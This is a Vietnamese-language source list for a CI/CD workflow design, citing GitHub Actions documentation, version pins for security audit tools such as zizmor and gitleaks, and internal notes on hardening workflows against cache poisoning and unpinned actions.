- GitHub — Troubleshooting required status checks (job bị bỏ qua do điều kiện báo "Success"; workflow bị bỏ qua do lọc nhánh/đường dẫn để check "Pending"): <https://docs.github.com/en/pull-requests/collaborating-with-pull-requests/collaborating-on-repositories-with-code-quality-features/troubleshooting-required-status-checks> — xác minh 2026-10-20
- GitHub — Workflow syntax (`jobs.<id>.needs`: job phụ thuộc bị bỏ qua khi job trước đỏ/skipped trừ khi dùng `always()`; `strategy.matrix`): <https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax> — xác minh 2026-10-20
- GitHub — Caching dependencies to speed up workflows (10 GB/repo, dọn sau 7 ngày, `setup-*` cache): <https://docs.github.com/en/actions/using-workflows/caching-dependencies-to-speed-up-workflows> — xác minh 2026-10-13
- GitHub — Control the concurrency of workflows and jobs: <https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/control-the-concurrency-of-workflows-and-jobs> — xác minh 2026-10-13
- GitHub — Events that trigger workflows (`schedule` ≥ 5 phút, trễ đầu giờ; `merge_group`): <https://docs.github.com/en/actions/writing-workflows/choosing-when-your-workflow-runs/events-that-trigger-workflows> — xác minh 2026-10-13
- GitHub — Managing environments for deployment (required reviewers ≤ 6, wait timer, deployment branches, prevent self-review): <https://docs.github.com/en/actions/managing-workflow-runs-and-deployments/managing-deployments/managing-environments-for-deployment> — xác minh 2026-10-13
- GitHub — REST Rules / rulesets: <https://docs.github.com/en/rest/repos/rules> — xác minh 2026-10-13
- pre-commit — dùng trong CI: <https://pre-commit.com/> — xác minh 2026-10-13
- The Twelve-Factor App — V. Build, release, run (chưa fetch riêng ngày 2026-10-13; III và X đã xác minh): <https://12factor.net/>
- Phiên bản (Go proxy/PyPI, xác minh 2026-10-13; zizmor, pinact xác minh lại 2026-11-24): actionlint v1.7.12, zizmor 1.33.1 (2026-11-22) (repo khung ghim ở `requirements-audit.txt`, đối chiếu 2026-10-30), gitleaks v8.30.1. pinact v5.0.2 (2026-10-25); ratchet (chưa xác minh).
- Khung cũ X-stored commit `1b80fe4`: `.github/workflows/ci.yml` (quality, e2e, protection-guard; bài học "xanh rỗng" khi thiếu `package.json`), `release.yml`, `secret-scan.yml`; `research/2026-10-13-old-framework-analysis.md` §4 (0/20 action ghim SHA, thiếu `permissions`).
- `research/2026-10-13-stored-catalog-extraction.md` §2.7, §2.11 (ma trận vệ sinh), §4; catalog `23-own-repos-lessons` §2.5, §3.3, §4.3, §8.1; `13-dev-stack-devops` §4b–4c.
- Catalog `www-donghanhcungban-org/stored` mục 12 §3f (workflow red-team chạy garak với khoá API chỉ khi push `main` hoặc chạy tay, không bao giờ trên `pull_request`, chạy trong thư mục trống để file trong PR không đè gói công cụ) — đọc 2026-10-16.
- Audit `cache-poisoning` của zizmor (từ v0.10.0) báo đọc cache trong workflow phát hành; từ v1.31.0 báo cả ghi cache khi trigger đặc quyền (`pull_request_target`, `workflow_run`, `issue_comment`) gặp `cache-mode: write`/`write-only`; cách sửa đầu là `cache-mode: none` ở cấp workflow/job ("fully resolves"), sau đó gỡ `actions/cache`, thêm `if:` theo trigger, hoặc đặt input của action (`package-manager-cache: false`, `enable-cache: false`, `lookup-only: true`) (`WF-CI-027`): <https://docs.zizmor.sh/audits/> — xác minh 2026-10-30.
